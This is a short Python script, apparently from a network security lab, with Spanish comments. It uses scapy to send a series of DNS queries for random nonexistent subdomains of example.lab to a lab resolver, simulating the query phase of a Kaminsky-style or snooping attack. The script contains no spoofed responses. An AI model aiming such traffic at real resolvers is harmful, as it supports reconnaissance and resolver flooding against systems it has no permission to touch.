"""
dns_attack.py
Genera tráfico DNS hacia el resolver pidiendo subdominios aleatorios
inexistentes de example.lab. Simula DNS snooping / fase de Kaminsky.
"""
from scapy.all import IP, UDP, DNS, DNSQR, send
import random, string, time, sys

RESOLVER_IP = "172.20.0.20"
DOMAIN = "example.lab"


def random_subdomain(length: int = 10) -> str:
    return "".join(random.choices(string.ascii_lowercase + string.digits, k=length))


def launch(num: int = 40, delay: float = 0.15):
    print(f"[*] Lanzando {num} consultas DNS a subdominios aleatorios de {DOMAIN} -> {RESOLVER_IP}")
    for i in range(num):
        sub = random_subdomain()
        qname = f"{sub}.{DOMAIN}"
        pkt = (
            IP(dst=RESOLVER_IP) /
            UDP(sport=random.randint(1024, 65535), dport=53) /
            DNS(rd=1, qd=DNSQR(qname=qname))
        )
        send(pkt, verbose=0)
        print(f"   [{i+1:02d}/{num}] -> {qname}")
        time.sleep(delay)
    print("[*] Ataque finalizado")


if __name__ == "__main__":
    n = int(sys.argv[1]) if len(sys.argv) > 1 else 40
    d = float(sys.argv[2]) if len(sys.argv) > 2 else 0.15
    launch(n, d)
